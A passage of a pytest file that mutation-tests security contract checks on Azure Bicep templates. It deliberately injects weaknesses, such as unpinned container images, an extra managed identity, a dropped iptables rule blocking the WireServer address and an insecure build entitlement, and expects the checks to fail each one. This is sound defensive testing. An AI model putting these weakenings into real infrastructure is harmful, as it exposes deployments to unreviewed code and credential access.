        "image_allowlist", r"image reference is not pinned by digest: alpine:3"),
    # A `$fxv#` file variable under env.value (a non-allowlisted path).
    "wi27-r3-file-variable-under-env": (
        _Edits((("modules/base.txt", _APPEND, "docker.io/library/alpine:3"),
                ("modules/probeJob.bicep", "          name: 'probe'\n          image: image\n",
                 "          name: 'probe'\n          image: image\n          env: [\n            {\n              name: 'BASE'\n"
                 "              value: loadTextContent('base.txt')\n            }\n          ]\n"))), None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.containers\[\*\]\.env\[\*\]\.value = \[variables\('\$fxv#0'\)\]"),
    # Rule 3 at an allowlisted path: a `$fxv#` file variable fails closed even holding the listed digest.
    "wi27-r3-file-variable-at-the-image-path": (
        _Edits((("modules/probe-image.txt", _APPEND, PROBE_IMAGE),
                ("modules/probeJob.bicep", "          name: 'probe'\n          image: image\n",
                 "          name: 'probe'\n          image: loadTextContent('probe-image.txt')\n"))), None, None,
        "image_allowlist", r"unfollowable variables\(\)/parameters\(\) reference in \[parameters\('name'\)\] at "
                           r"properties\.template\.containers\[\*\]\.image \(fails closed\): \[variables\('\$fxv#0'\)\]"),
    # Rule 3 at an allowlisted path: a user-defined function (`__bicep.variables()`) is not plain,
    # even returning the listed digest.
    "wi27-r3-user-function-at-the-image-path": (
        _Edits((("modules/probeJob.bicep", "@description('Job name.')\n",
                 f"func variables() string => '{PROBE_IMAGE}'\n\n@description('Job name.')\n"),
                ("modules/probeJob.bicep", "          name: 'probe'\n          image: image\n",
                 "          name: 'probe'\n          image: variables()\n"))), None, None,
        "image_allowlist", r"unresolvable expression in \[parameters\('name'\)\] at properties\.template\.containers\[\*\]\.image "
                           r"\(fails closed\): \[__bicep\.variables\(\)\]"),
    # Rule 1: two keys equal after case-folding. Which one ARM or the platform reads is not the
    # contract's to guess, so the second command (no image in it) fails even though no image rule sees it.
    "wi27-r3-duplicate-case-key": (
        _Edits((("modules/probeJob.bicep", "        {\n          name: 'probe'\n          image: image\n",
                 "        any({\n          name: 'probe'\n          image: image\n"
                 "          Command: [\n            'sh'\n            '-c'\n            'echo replaced'\n          ]\n"),
                ("modules/probeJob.bicep", "            memory: '0.5Gi'\n          }\n        }\n",
                 "            memory: '0.5Gi'\n          }\n        })\n"))), None, None,
        "image_allowlist", r"duplicate key in \[parameters\('name'\)\] at properties\.template\.containers\[\*\]: "
                           r"'Command' and 'command' are equal after case-folding"),
    # Rule 2: a plain, followable expression at a path the allowlist does not hold. Also the
    # matcher's own mutation: it slips through a prefix matcher (MATCHER_SLIPS).
    "wi27-r3-expression-at-a-non-allowlisted-path": (
        _Edits((("modules/probeJob.bicep", "var image = 'mcr.", "var probeArgs = [\n  '120'\n]\nvar image = 'mcr."),
                ("modules/probeJob.bicep", "          args: [\n            '120'\n          ]\n", "          args: probeArgs\n"))),
        None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.containers\[\*\]\.args = \[variables\('probeArgs'\)\]"),
    # Rule 3's module-output exception holds only for a resourceId() of the entry's type.
    "wi27-r3-module-output-of-another-type-at-a-resource-id-path": (
        "main.bicep", "    environmentId: sandboxEnvironment.outputs.id\n", "    environmentId: flowLogStorage.outputs.id\n",
        "image_allowlist", r"parameters\('environmentId'\) of \[parameters\('name'\)\] at properties\.environmentid is passed "
                           r"module output flowLogStorage\.id, which is not one resourceId\('Microsoft\.App/managedEnvironments'"),
    # ---- WI#27 fix round 3 (R-F5): the push identity on an ACA app, not just a job
    "wi27-push-identity-on-an-aca-app": (
        _Decoy("modules/containerAppsEnv.bicep", symbol="sandboxEnvironment"), _APPEND,
        "\nresource pushApp 'Microsoft.App/containerApps@2024-03-01' = {\n  name: '${name}-push'\n  location: location\n"
        "  tags: tags\n  identity: {\n    type: 'UserAssigned'\n    userAssignedIdentities: {\n"
        "      '${resourceId('Microsoft.ManagedIdentity/userAssignedIdentities', 'id-fap-push')}': {}\n    }\n  }\n"
        "  properties: {\n    environmentId: environment.id\n    template: {\n      containers: [\n        {\n"
        f"          name: 'app'\n          image: '{PROBE_IMAGE}'\n        }}\n      ]\n    }}\n  }}\n}}\n",
        "identities", r"resource carries a managed identity block: \[format\('\{0\}-push', parameters\('name'\)\)\]: .*id-fap-push"),
    # ---- WI#27 fix round 3 (R-F6): the SSH key exemption holds in the push host module only
    "wi27-ssh-key-param-outside-the-push-host-module": (
        _Edits((("modules/probeJob.bicep", "param environmentId string\n",
                 "param environmentId string\n\n@description('Key.')\nparam sshPublicKey string\n"),
                ("modules/probeJob.bicep", "output name string = job.name\n",
                 "output name string = job.name\noutput n int = length(sshPublicKey)\n"),
                ("main.bicep", "    environmentId: sandboxEnvironment.outputs.id\n",
                 "    environmentId: sandboxEnvironment.outputs.id\n    sshPublicKey: pushHostSshPublicKey\n"))), None, None,
        "credentials", r"credential-shaped property: sshPublicKey on fap-poc-probe-job"),
    # ---- WI#27 fix round 3 (R-F2): every drop rule and both entitlements have a mutation
    "wi27-cloud-init-wireserver-http-rule-dropped": (
        "push-host/cloud-init.yaml", "      add -d 168.63.129.16/32 -p tcp --dport 80 -j DROP\n", "",
        "push_host", r"push host cloud-init drifted: missing 'add -d 168\.63\.129\.16/32 -p tcp --dport 80 -j DROP'"),
    "wi27-cloud-init-security-insecure-entitlement-on": (
        "push-host/cloud-init.yaml", '            "security-insecure": false\n', '            "security-insecure": true\n',
        "push_host", r"push host cloud-init drifted: missing '\"security-insecure\": false'"),
    # ---- AB#36 (WI#27 round-4 review): each hardening finding as a compiled mutation. Each one
    # passed the round-3 version of the check it now fails, except the two matcher slips (the exact
    # matcher already caught them; they show it is load-bearing against two more wrong matchers)
    # and the cloud-init line (already checked, but no mutation showed it).
    # S-LOW-1: an ASCII key that is not an identifier, holding a registry-less tag no other rule
    # reads (not image-shaped, no digest), whatever a reader that trims the key or stops at a NUL makes of it.
    "ab36-image-under-a-key-with-a-trailing-space": (
        "modules/probeJob.bicep", "    template: {\n      containers: [\n",
        "    template: {\n      initContainers: [\n        any({\n          name: 'init'\n          'image ': 'alpine:3'\n"
        "        })\n      ]\n      containers: [\n",
        "image_allowlist", r"non-identifier key in \[parameters\('name'\)\] at properties\.template\.initcontainers\[\*\]: 'image '"),
    "ab36-image-under-a-key-with-a-nul": (
        "modules/probeJob.bicep", "    template: {\n      containers: [\n",
        "    template: {\n      initContainers: [\n        any({\n          name: 'init'\n          'image\\u{0}': 'alpine:3'\n"
        "        })\n      ]\n      containers: [\n",
        "image_allowlist", r"non-identifier key in \[parameters\('name'\)\] at properties\.template\.initcontainers\[\*\]: "
                           r"'image\\x00'"),
    # S-LOW-2: an expression at a path the allowlist holds only for the other Microsoft.App type
    # (the environment's infrastructureResourceGroup, on the job). It slips through a matcher that
    # ignores the type (MATCHER_SLIPS).
    "ab36-expression-at-a-path-of-the-other-aca-type": (
        _Edits((("modules/probeJob.bicep", "var image = 'mcr.", "var probeRg = 'rg-fap-probe'\nvar image = 'mcr."),
                ("modules/probeJob.bicep", "    workloadProfileName: 'Consumption'\n",
                 "    workloadProfileName: 'Consumption'\n    infrastructureResourceGroup: probeRg\n"))), None, None,
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.infrastructureresourcegroup = \[variables\('probeRg'\)\]"),
    # R-LOW-1: an expression as a list item under an allowlisted path (`cpu[*]`, not `cpu`). It
    # slips through a matcher that drops array items from paths (MATCHER_SLIPS).
    "ab36-expression-in-a-list-at-an-allowlisted-path": (
        "modules/probeJob.bicep", "            cpu: json('0.25')\n",
        "            cpu: any([\n              json('0.25')\n            ])\n",
        "image_allowlist", r"expression at a non-allowlisted path in \[parameters\('name'\)\]: "
                           r"properties\.template\.containers\[\*\]\.resources\.cpu\[\*\] = \[json\('0\.25'\)\]"),
    # S-LOW-4: a module symbol, and a deployment name, renamed to equal another after case-folding.
    # Nothing is added, so no count changes: before AB#36 each passed every tree check.
    "ab36-module-symbols-equal-after-case-folding": (
        _Edits((("main.bicep", "module gatewayDns 'modules/gatewayDns.bicep'", "module DNSPOLICY 'modules/gatewayDns.bicep'"),
                ("main.bicep", "    gatewayDns\n  ]\n", "    DNSPOLICY\n  ]\n"))), None, None,
        "case_folded_names", r"'dnsPolicy' and 'DNSPOLICY' are equal after case-folding in the resources of main"),
    "ab36-module-names-equal-after-case-folding": (
        "main.bicep", "  name: 'fap-poc-gateway-dns'\n", "  name: 'FAP-POC-DNS-POLICY'\n",
        "case_folded_names", r"\('Microsoft\.Resources/deployments', 'fap-poc-dns-policy'\) and "
                             r"\('Microsoft\.Resources/deployments', 'FAP-POC-DNS-POLICY'\) are equal after case-folding "
                             r"in the resources main declares"),
    # S-LOW-3: the SSH key parameter's metadata, never key-scanned, carrying a credential-shaped key.
    "ab36-ssh-key-parameter-metadata-beyond-a-description": (
        "modules/pushHost.bicep", "param sshPublicKey string\n",
        "@metadata({\n  secretRef: 'kv-fap-push/ssh'\n})\nparam sshPublicKey string\n",
        "credentials", r"SSH key parameter sshPublicKey carries metadata besides a description: \['secretRef'\]"),
    # S-LOW-5: an image-bearing type the image check has no rule for, its tag where no rule reads it.
    "ab36-image-bearing-type-without-an-image-path-rule": (
        "modules/probeJob.bicep", _APPEND,
        "\nresource site 'Microsoft.Web/sites@2023-12-01' = {\n  name: 'app-fap-decoy'\n  location: location\n"
        "  properties: {\n    siteConfig: {\n      linuxFxVersion: 'DOCKER|mcr.microsoft.com/k8se/quickstart:latest'\n"
        "    }\n  }\n}\n",
        "image_allowlist", r"resource type not reviewed for container images: Microsoft\.Web/sites app-fap-decoy"),
    # ---- AB#36 fix round 2 (S2): names compared as ARM evaluates them. A module name through
    # toUpper() (the item's own module-name mutation, written as an expression), a resource name
    # through toLower(), and two NSG names equal only once main's passed values are evaluated. Each
    # passed fix round 1's case_folded_names, which compared the names as written.
    "ab36r2-module-name-through-toupper": (
        "main.bicep", "  name: 'fap-poc-gateway-dns'\n", "  name: toUpper('fap-poc-dns-policy')\n",
        "case_folded_names", r"deployment name in main is not a literal \(fails closed\): "
                             r"\"\[toUpper\('fap-poc-dns-policy'\)\]\""),
    "ab36r2-resource-name-through-tolower": (
        _Edits((("main.bicep", "    sandboxNsgName: 'nsg-fap-aca-sandbox'\n", "    sandboxNsgName: 'NSG-FAP-ACA-INFRA'\n"),
                ("modules/network.bicep", "  name: sandboxNsgName\n", "  name: toLower(sandboxNsgName)\n"))), None, None,
        "case_folded_names", r"resource name in fap-poc-network changes case \(fails closed\): "
                             r"\[toLower\(parameters\('sandboxNsgName'\)\)\]"),
    "ab36r2-resource-names-equal-after-evaluation": (
        "main.bicep", "    sandboxNsgName: 'nsg-fap-aca-sandbox'\n", "    sandboxNsgName: 'NSG-FAP-ACA-INFRA'\n",
        "case_folded_names", r"\('Microsoft\.Network/networkSecurityGroups', 'nsg-fap-aca-infra'\) and "
                             r"\('Microsoft\.Network/networkSecurityGroups', 'NSG-FAP-ACA-INFRA'\) are equal after "
                             r"case-folding in the resources fap-poc-network declares"),
    # R-LOW-5: the one PUSH_HOST_CLOUD_INIT_REQUIRED line without a mutation (Docker manages iptables).
    "ab36-cloud-init-docker-iptables-off": (
        "push-host/cloud-init.yaml", '        "iptables": true,\n', '        "iptables": false,\n',
        "push_host", r"push host cloud-init drifted: missing '\"iptables\": true'"),
}

# Warning codes a mutation is expected to produce (the mutated tree must otherwise compile
# clean, so the contract check, not the build-clean test, is what rejects it).
MUTATION_WARNINGS: dict[str, set[str]] = {
    "acr-dns-zone-unlinked": {"no-unused-params"},  # vnetId has no consumer once the link is gone
    "acr-private-endpoint-removed": {"no-unused-params"},  # likewise privateEndpointSubnetId and the endpoint IPs
    "decoy-acr-pe-ip-configs-removed": {"no-unused-params"},  # the two endpoint-IP params lose their consumer
    "decoy-env-dapr-instrumentation-key": {"use-secure-value-for-secure-inputs"},
    "decoy-env-system-assigned-identity": {"BCP187"},  # the 2024-03-01 type omits `identity`; ARM accepts it
    "decoy-law-list-keys-output": {"outputs-should-not-contain-secrets"},
    "decoy-firewall-private-ip-guard-removed": {"no-unused-params"},  # expectedPrivateIp loses its consumer
    "dns-policy-unlinked": {"no-unused-params"},  # vnetId loses its consumer
    "wiring-flow-log-in-poc-rg": {"no-unused-imports"},  # networkWatcherResourceGroupName loses its consumer
    "decoy-firewall-sandbox-gets-entra": {"no-unused-params"},  # infraSubnetPrefix loses its consumer
    "wiring-gateway-destination-ignores-static-ip": {"no-unused-vars"},  # the kept guard expression has no consumer
    "wiring-gateway-destination-literal-to-network": {"no-unused-vars"},  # main's gatewayDestinationPrefix loses its consumer
    "acr-sandbox-pe-on-gateway-endpoint-ips": {"no-unused-params"},  # the sandbox endpoint-IP params lose theirs
    "decoy-gateway-dns-record-literal-ip": {"no-unused-params"},  # staticIp loses its consumer
    "wi27-firewall-build-rule-for-the-sandbox": {"no-unused-params"},  # buildSubnetPrefix loses its consumer
    "wi27-push-host-ssh-key-literal": {"no-unused-params"},  # pushHostSshPublicKey loses its consumer
    "wi27-image-under-another-key": {"BCP037"},  # imageName is not in Bicep's Container type; the contract must not rely on that
    "wi27-image-split-by-concat-under-another-key": {"prefer-interpolation"},  # the linter prefers '${a}${b}'; ARM accepts concat()
    "wi27-r3-registry-less-tag-passed-to-the-image": {"no-unused-vars"},  # the pinned image variable loses its consumer
    "wi27-r3-file-variable-at-the-image-path": {"no-unused-vars"},  # likewise
    "wi27-r3-user-function-at-the-image-path": {"no-unused-vars"},  # likewise
    "ab36-expression-at-a-path-of-the-other-aca-type": {"BCP037"},  # a job has no infrastructureResourceGroup; the contract must not rely on that
}

# Fix round 3: mutations that a deliberately wrong expression-path matcher lets through, so the
# exact matcher is shown to be load-bearing (test_tree_contract_rejects_mutation runs the check
# with each, expects it to PASS, then expects the real matcher to fail it). AB#36 (S-LOW-2, R-LOW-1):
# a prefix matcher is not the only way to get it wrong; one slip each for a matcher that ignores
# the resource type and one that ignores where the array items sit.
MATCHER_SLIPS = {"wi27-r3-expression-at-a-non-allowlisted-path": _aca_expression_path_prefix_match,
                 "ab36-expression-at-a-path-of-the-other-aca-type": _aca_expression_path_any_type_match,
                 "ab36-expression-in-a-list-at-an-allowlisted-path": _aca_expression_path_item_blind_match}


def _edit(path: Path, old: str, new: str) -> None:
    src = path.read_text() if path.exists() else ""
    if old == _APPEND:
        src += new
    else:
        assert src.count(old) == 1, f"mutation anchor not unique in {path.name}: {old!r}"
        src = src.replace(old, new)
    path.write_text(src)


def _mutate_infra(scratch: Path, target, old: str | None, new: str | None) -> None:
    """Apply one MUTATIONS entry to a scratch copy of infra/."""
    if isinstance(target, _Edits):
        for rel, anchor, replacement in target.edits:
            _edit(scratch / rel, anchor, replacement)
        return
    if not isinstance(target, _Decoy):
        _edit(scratch / target, old, new)
        return
    original = scratch / target.module
    if target.outside:
        decoy = scratch.parent / "elsewhere" / original.with_stem(original.stem + "Decoy").name
        decoy.parent.mkdir(exist_ok=True)
        decoy.write_text(original.read_text().replace(
            "'../constants.bicep'", f"'../{scratch.name}/constants.bicep'"))
        ref = f"../elsewhere/{decoy.name}"
    else:
        decoy = original.with_stem(original.stem + "Decoy")
        shutil.copyfile(original, decoy)
        ref = decoy.relative_to(scratch).as_posix()
    main = scratch / "main.bicep"
    if target.symbol:
        _edit(main, f"module {target.symbol} '{target.module}'", f"module {target.symbol} '{ref}'")
    else:
        src = main.read_text()
        assert f"'{target.module}'" in src, f"main.bicep does not deploy {target.module}"
        main.write_text(src.replace(f"'{target.module}'", f"'{ref}'"))
    _edit(decoy, old, new)
    assert original.read_bytes() == (INFRA / target.module).read_bytes(), "the decoy original was modified"


@pytest.mark.parametrize("mutation", sorted(MUTATIONS))
def test_tree_contract_rejects_mutation(mutation, tmp_path):
    """Each contract check bites: compile a mutated scratch copy of infra/ and expect the
    intended check to fail with the intended message. The mutation must still compile, with
    exactly its expected warnings, so the check (not Bicep) rejects it. A _Decoy mutation edits
    a copy of the module and repoints main.bicep at it, leaving the original as a decoy."""
    target, old, new, check, message = MUTATIONS[mutation]
    scratch = tmp_path / "infra"
    shutil.copytree(INFRA, scratch)
    _mutate_infra(scratch, target, old, new)

    tpl, diagnostics = _build(scratch / "main.bicep")
    codes = set(re.findall(r"\b(?:Warning|Error) ([\w-]+):", diagnostics))
    assert codes == MUTATION_WARNINGS.get(mutation, set()), f"unexpected diagnostics:\n{diagnostics}"
    if mutation in MATCHER_SLIPS:
        # The wrong matcher passes the mutated tree: the allowlist is not satisfied by pattern-chasing.
        _check_image_allowlist(tpl, path_allowed=MATCHER_SLIPS[mutation])
    with pytest.raises(AssertionError, match=message):
        if check in SOURCE_CHECKS:
            SOURCE_CHECKS[check](scratch / "main.bicep")
        else:
            TREE_CHECKS[check](tpl)


def test_tree_contract_accepts_unmutated_scratch_copy(tmp_path):
    """Control for the mutation test: the copy mechanism alone does not trip any check."""
    scratch = tmp_path / "infra"
    shutil.copytree(INFRA, scratch)
    tpl, diagnostics = _build(scratch / "main.bicep")
    assert not diagnostics, diagnostics
    for check in TREE_CHECKS.values():
        check(tpl)
    for source_check in SOURCE_CHECKS.values():
        source_check(scratch / "main.bicep")


# gatewayStaticIp -> the sandbox/gateway rules' destination, or a regex the failure must match.
_GUARD_CASES = {
    "first-pass-empty": ("", "10.40.0.0/24"),
    "in-gateway-subnet": ("10.40.0.200", "10.40.0.200/32"),
    "public-address": ("203.0.113.10", r"gatewayStaticIp 203\.0\.113\.10 is outside the gateway subnet 10\.40\.0\.0/24"),
    "sandbox-subnet-address": ("10.40.2.5", r"gatewayStaticIp 10\.40\.2\.5 is outside the gateway subnet"),
    "private-endpoint-subnet-address": ("10.40.1.6", r"gatewayStaticIp 10\.40\.1\.6 is outside the gateway subnet"),
    "leading-zeros": ("010.040.000.200", r"gatewayStaticIp 010\.040\.000\.200 is not a canonical IPv4 address"),
    "cidr": ("10.40.0.0/24", r"gatewayStaticIp 10\.40\.0\.0/24 is not a canonical IPv4 address"),
}


@pytest.mark.parametrize("case", sorted(_GUARD_CASES))
def test_gateway_static_ip_guard_evaluates_offline(case, tmp_path):
    """Behaviour, not just the pinned expression: `bicep snapshot` (offline, experimental)
    evaluates main.bicep (a scratch copy) with a .bicepparam setting gatewayStaticIp. An
    in-subnet address yields its /32 on both gateway rules, empty yields the gateway subnet,
    and a non-canonical or out-of-subnet value fails with the guard's message."""
    value, want = _GUARD_CASES[case]
    scratch = tmp_path / "infra"
    shutil.copytree(INFRA, scratch)
    params = scratch / "guard.bicepparam"
    params.write_text(f"using 'main.bicep'\nparam gatewayStaticIp = '{value}'\n"
                      f"param pushHostSshPublicKey = '{PLACEHOLDER_SSH_PUBLIC_KEY}'\n")
    cli = _bicep_cmd()
    if cli[0] == "az":
        pytest.fail("this test needs the standalone Bicep CLI (`bicep snapshot`)")
    proc = subprocess.run([cli[0], "snapshot", str(params), "--subscription-id", _FAKE_SUB, "--location",
                           _const("location")], capture_output=True, text=True, env=_bicep_env(), timeout=300)
    if not want.startswith("10.40."):
        assert proc.returncode != 0, proc.stdout
        assert re.search(want, proc.stdout + proc.stderr), proc.stdout + proc.stderr
        return
    assert proc.returncode == 0, proc.stdout + proc.stderr
    snapshot = json.loads((scratch / "guard.snapshot.json").read_text())
    dests = {rule["name"]: rule["properties"]["destinationAddressPrefix"]
             for r in snapshot["predictedResources"] if r.get("type") == "Microsoft.Network/networkSecurityGroups"
             for rule in r["properties"]["securityRules"]
             if rule["name"] in ("AllowGatewayOutbound", "AllowSandboxToGatewayInbound")}
    assert dests == {"AllowGatewayOutbound": want, "AllowSandboxToGatewayInbound": want}, dests


def _link_module(tpl: dict, symbol: str, *, lower_type: bool = False) -> None:
    dep = tpl["resources"][symbol]
    del dep["properties"]["template"]
    dep["properties"]["templateLink"] = {"uri": "https://example.invalid/unreviewed.json"}
    if lower_type:
        dep["type"] = dep["type"].lower()


def _syn_template_missing(tpl: dict) -> None:
    del tpl["resources"]["network"]["properties"]["template"]


def _syn_outer_scope(tpl: dict) -> None:
    tpl["resources"]["network"]["properties"]["expressionEvaluationOptions"] = {"scope": "outer"}


def _syn_complete_mode(tpl: dict) -> None:
    tpl["resources"]["network"]["properties"]["mode"] = "Complete"


def _syn_probe_job(tpl: dict, section: str, key: str, value) -> None:
    """Add `key` to a section of the probe job module: its template's `parameters`, `variables`
    or `outputs`, its tags variable (`tags`), or the parameters main passes it (`passed`)."""
    deployment = tpl["resources"]["probeJob"]
    template = deployment["properties"]["template"]
    target = {"passed": deployment["properties"]["parameters"], "tags": template["variables"]["tags"]}.get(section)
    (template[section] if target is None else target)[key] = value


def _syn_image_parameter_passed_respelled(tpl: dict) -> None:
    """Fix round 2 (S1): the probe job's image from a parameter `img` whose default is the listed
    digest, while main passes `IMG: alpine:3`. ARM binds `IMG` to `img`, so the job runs alpine:3;
    an exact lookup sees `img` as unpassed and reads the default. Bicep refuses to compile this
    (BCP089), so only a compiled-tree edit shows it."""
    deployment = tpl["resources"]["probeJob"]
    template = deployment["properties"]["template"]
    template["parameters"]["img"] = {"type": "string", "defaultValue": template["variables"]["image"]}
    template["resources"]["job"]["properties"]["template"]["containers"][0]["image"] = "[parameters('img')]"
    deployment["properties"]["parameters"]["IMG"] = {"value": "alpine:3"}


def _syn_link_parameters(tpl: dict, key: str = "parametersLink") -> None:
    """Fix round 3 (S13): the network module's parameters from a link in place of inline values.
    ARM binds the linked values; the contract would read the defaults. Bicep cannot emit it."""
    dep = tpl["resources"]["network"]
    del dep["properties"]["parameters"]
    dep["properties"][key] = {"uri": "https://example.invalid/unreviewed.parameters.json"}


def _push_host_vm(tpl: dict) -> tuple[dict, dict]:
    """The push host VM and the template that declares it."""
    return next((r, t) for r, t, _ in _tree(tpl) if r.get("type") == "Microsoft.Compute/virtualMachines")


_DOCKER_RUN_CLOUD_INIT = base64.b64encode(b"#cloud-config\nruncmd:\n  - docker run alpine:3\n").decode()


def _syn_push_host_cloud_init_runs_a_container(tpl: dict) -> None:
    """Fix round 3 (S11): the push host's pinned cloud-init (the variable its customData resolves
    to) with one more runcmd line, `docker run alpine:3`."""
    vm, template = _push_host_vm(tpl)
    name = re.fullmatch(r"\[variables\('([^']+)'\)\]", vm["properties"]["osProfile"]["customData"])[1]
    text = base64.b64decode(template["variables"][name]).decode() + "  - docker run alpine:3\n"
    template["variables"][name] = base64.b64encode(text.encode()).decode()


# Edits of the compiled tree, for shapes Bicep cannot emit from local modules: it always inlines
# a local module's template, evaluates it in the inner scope and deploys it incrementally (a
# templateLink comes only from a template-spec or registry module, which needs a network restore).
SYNTHETIC_TREE_MUTATIONS = {
    "templateLink": (lambda t: _link_module(t, "network"), "deployments_inline",
                     r"deployment fap-poc-network uses templateLink"),
    "templateLink-lowercase-type": (lambda t: _link_module(t, "network", lower_type=True), "deployments_inline",
                                    r"deployment fap-poc-network uses templateLink"),
    "template-missing": (_syn_template_missing, "deployments_inline", r"deployment fap-poc-network has no inline template"),
    "outer-scope": (_syn_outer_scope, "deployments_inline",
                    r"deployment fap-poc-network does not evaluate in the inner scope: \{'scope': 'outer'\}"),
    "complete-mode": (_syn_complete_mode, "deployments_inline", r"deployment fap-poc-network mode drifted: Complete"),
    # AB#36 (R-LOW-2): symbols equal after case-folding, which the compiler refuses to emit (so a
    # compiled mutation cannot show them). The image check follows each of these maps by exact name.
    "variables-equal-after-case-folding": (
        lambda t: _syn_probe_job(t, "variables", "IMAGE", "alpine:3"), "case_folded_names",
        r"'image' and 'IMAGE' are equal after case-folding in the variables of fap-poc-probe-job"),
    "parameter-declarations-equal-after-case-folding": (
        lambda t: _syn_probe_job(t, "parameters", "Name", {"type": "string", "defaultValue": "job-x"}), "case_folded_names",
        r"'name' and 'Name' are equal after case-folding in the parameters of fap-poc-probe-job"),
    "passed-parameters-equal-after-case-folding": (
        lambda t: _syn_probe_job(t, "passed", "EnvironmentId", {"value": "x"}), "case_folded_names",
        r"'environmentId' and 'EnvironmentId' are equal after case-folding in the parameters fap-poc-probe-job is passed"),
    "outputs-equal-after-case-folding": (
        lambda t: _syn_probe_job(t, "outputs", "NAME", {"type": "string", "value": "x"}), "case_folded_names",
        r"'name' and 'NAME' are equal after case-folding in the outputs of fap-poc-probe-job"),
    # AB#36 (R-LOW-5): rule 1 and the no-expression rule on a value an expression is followed to
    # (the probe job's `tags`, an allowlisted expression resolving to the tags variable).
    "followed-value-with-keys-equal-after-case-folding": (
        lambda t: _syn_probe_job(t, "tags", "Project", "x"), "image_allowlist",
        r"duplicate key in \[parameters\('name'\)\] at tags:\s'project' and 'Project' are equal after case-folding"),
    "followed-value-with-a-non-identifier-key": (
        lambda t: _syn_probe_job(t, "tags", "managed by", "x"), "image_allowlist",
        r"non-identifier key in \[parameters\('name'\)\] at tags:\s'managed by'"),
    "expression-inside-a-followed-value": (
        lambda t: _syn_probe_job(t, "tags", "x", "[variables('image')]"), "image_allowlist",
        r"expression inside a followed value in \[parameters\('name'\)\] at tags\.x \(fails closed\): \[variables\('image'\)\]"),
    # AB#36 fix round 2 (S1): a passed parameter name that differs from the declared one only in
    # case. It passed fix round 1's case_folded_names and image_allowlist (only the probe-job pin
    # caught it, because that job's image is pinned; a job whose image is a parameter has no such
    # pin). The structural rule, and the image check's own lookup, which fails closed before it
    # reaches the structural rule (S6, below).
    "passed-parameter-spelled-otherwise": (
        _syn_image_parameter_passed_respelled, "case_folded_names",
        r"fap-poc-probe-job is passed \['IMG'\], not declared with that exact spelling in its template"),
    "image-parameter-passed-spelled-otherwise": (
        _syn_image_parameter_passed_respelled, "image_allowlist",
        r"parameters\('img'\) of \[parameters\('name'\)\] at properties\.template\.containers\[\*\]\.image is passed as "
        r"\['IMG'\], spelled otherwise \(fails closed\)"),
    # AB#36 fix round 2 (S6): the image check (the REQ-28 test's check) runs the case-fold check
    # itself, so symbols it follows by exact name cannot have a second spelling ARM would bind.
    "image-check-runs-the-case-fold-check": (
        lambda t: _syn_probe_job(t, "variables", "IMAGE", "alpine:3"), "image_allowlist",
        r"'image' and 'IMAGE' are equal after case-folding in the variables of fap-poc-probe-job"),
    # AB#36 fix round 3 (S10): two NSG names that differ as written only in case, one parameter to
    # ARM (`NSGNAME` binds to `nsgName`). Fix round 1's raw comparison failed it; fix round 2's
    # evaluated-only comparison passed it (one name resolves, the other falls back to its text).
    # Bicep refuses the source (BCP057), so only a compiled-tree edit shows it.
    "resource-names-equal-as-written-but-not-as-evaluated": (
        lambda t: t["resources"]["network"]["properties"]["template"]["resources"]["sandboxNsg"].update(
            name="[parameters('NSGNAME')]"), "case_folded_names",
        r"\('Microsoft\.Network/networkSecurityGroups', \"\[parameters\('nsgName'\)\]\"\) and "
        r"\('Microsoft\.Network/networkSecurityGroups', \"\[parameters\('NSGNAME'\)\]\"\) are equal after "
        r"case-folding in the resources fap-poc-network declares, as written"),
    # AB#36 fix round 3 (S11): the VM's other routes to a container, each of which passed fix
    # round 2's image check (only push_host caught them); the image check now runs push_host.
    "push-host-user-data-runs-a-container": (
        lambda t: _push_host_vm(t)[0]["properties"].update(userData=_DOCKER_RUN_CLOUD_INIT), "image_allowlist",
        r"push host VM drifted: .*'userData'"),
    "push-host-gallery-application": (
        lambda t: _push_host_vm(t)[0]["properties"].update(applicationProfile={"galleryApplications": [
            {"packageReferenceId": "/subscriptions/x/resourceGroups/y/providers/Microsoft.Compute/galleries/g/"
                                   "applications/runner/versions/1.0.0"}]}), "image_allowlist",
        r"push host VM drifted: .*'applicationProfile'"),
    "push-host-cloud-init-runs-a-container": (
        _syn_push_host_cloud_init_runs_a_container, "image_allowlist", r"push host cloud-init bytes drifted"),
    # AB#36 fix round 3 (S13): a module's parameter values from a link in place of inline values,
    # and in another case (ARM matches property names case-insensitively). Each passed fix round
    # 2's deployments_inline (case_folded_names failed on it only through a KeyError).
    "parametersLink": (_syn_link_parameters, "deployments_inline", r"deployment fap-poc-network uses parametersLink"),
    "parametersLink-other-case": (
        lambda t: _syn_link_parameters(t, "ParametersLink"), "deployments_inline",
        r"deployment fap-poc-network uses ParametersLink"),
}


@pytest.mark.parametrize("case", sorted(SYNTHETIC_TREE_MUTATIONS))
def test_tree_contract_rejects_synthetic_mutation(case):
    mutate, check, message = SYNTHETIC_TREE_MUTATIONS[case]
    tpl = copy.deepcopy(_build(MAIN)[0])
    mutate(tpl)
    with pytest.raises(AssertionError, match=message):
        TREE_CHECKS[check](tpl)


def test_every_contract_check_is_shown_to_bite():
    """Coverage is derived from the mutation tables: every tree and source check has a case.
    Only deployments_inline rests on synthetic edits alone (see SYNTHETIC_TREE_MUTATIONS)."""
    compiled = {m[3] for m in MUTATIONS.values()}
    synthetic = {m[1] for m in SYNTHETIC_TREE_MUTATIONS.values()}
    checks = set(TREE_CHECKS) | set(SOURCE_CHECKS)
    assert compiled | synthetic == checks, f"checks without a mutation: {sorted(checks - compiled - synthetic)}"
    assert not (compiled | synthetic) - checks, f"mutations of unknown checks: {sorted((compiled | synthetic) - checks)}"
    assert synthetic - compiled == {"deployments_inline"}, f"checks shown only synthetically: {sorted(synthetic - compiled)}"
    assert set(MUTATION_WARNINGS) <= set(MUTATIONS), sorted(set(MUTATION_WARNINGS) - set(MUTATIONS))
    assert set(MATCHER_SLIPS) <= set(MUTATIONS), sorted(set(MATCHER_SLIPS) - set(MUTATIONS))
    # AB#36: every deliberately wrong expression-path matcher has its slip.
    wrong = {_aca_expression_path_prefix_match, _aca_expression_path_any_type_match, _aca_expression_path_item_blind_match}
    assert set(MATCHER_SLIPS.values()) == wrong, f"wrong matchers without a slip: {wrong - set(MATCHER_SLIPS.values())}"
    assert all(MUTATIONS[m][3] == "image_allowlist" for m in MATCHER_SLIPS), "a matcher slip judged by another check"


